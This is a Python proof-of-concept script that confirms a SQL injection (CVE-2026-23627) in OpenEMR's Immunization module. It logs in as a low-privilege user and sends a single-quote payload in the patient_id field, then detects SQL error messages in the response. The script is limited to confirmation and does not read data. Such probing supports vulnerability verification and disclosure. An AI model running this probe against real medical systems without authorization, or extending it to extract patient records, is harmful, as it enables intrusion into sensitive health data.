#!/usr/bin/env python3
"""
CVE-2026-23627 - OpenEMR < 8.0.0 Immunization module SQL injection (read/confirm only)

The Zend Immunization module's ImmunizationController concatenates each comma-split POST
`patient_id` value directly into SQL (p.pid = ('<val>') or p.fname like ('%<val>%') ...) with
NO escaping (contrast: $query_codes is passed through add_escape_custom). A single quote in
patient_id therefore breaks into the query -> SQL injection (CWE-89).

Read/confirm only, error-based differential (no data read or changed): a benign numeric
patient_id returns a normal result page, while patient_id containing a single quote triggers a
SQL syntax error, proving the value reaches SQL unescaped.

Routed to 8081 (7.0.4.0, < 8.0.0). Two-phase session login; Immunization zend module enabled.
"""
import argparse, os, sys
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from _amender_lib import session_login, get_csrf

EP = "/interface/modules/zend_modules/public/immunization"
ERRMARK = ("you have an error", "sql syntax", "query failed", "sqlstate", "exception")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", default="http://127.0.0.1:8081")
    ap.add_argument("--user", default="lowpriv")
    ap.add_argument("--password", default=os.environ.get("AMENDER_PASSWORD", "pass"))
    ap.add_argument("--site", default="default")
    ap.add_argument("--probe-file", dest="probe_file", default="")
    a, _ = ap.parse_known_args()
    sess = session_login(a.target, a.site, a.user, a.password)
    if sess is None:
        print("[-] login failed"); return 2
    tok = get_csrf(sess, a.target, a.site)

    def post(pid):
        r = sess.post(a.target + EP, data={"patient_id": pid, "csrf_token_form": tok},
                      timeout=40, verify=False)
        return r.status_code, r.text.lower()

    b_sc, b_body = post("1")
    i_sc, i_body = post("1'")
    benign_ok = not any(m in b_body for m in ERRMARK)
    inj_err = any(m in i_body for m in ERRMARK)
    print(f"[proof] patient_id=1 -> http {b_sc} (sql_error={not benign_ok}); "
          f"patient_id=1' -> http {i_sc} (sql_error={inj_err})")
    if benign_ok and inj_err:
        print("[+] CVE-2026-23627 CONFIRMED - a single quote in patient_id triggered a SQL error "
              "(value concatenated into the query unescaped). No data read or changed.")
        return 0
    print("[-] not confirmed"); return 2


if __name__ == "__main__":
    sys.exit(main())
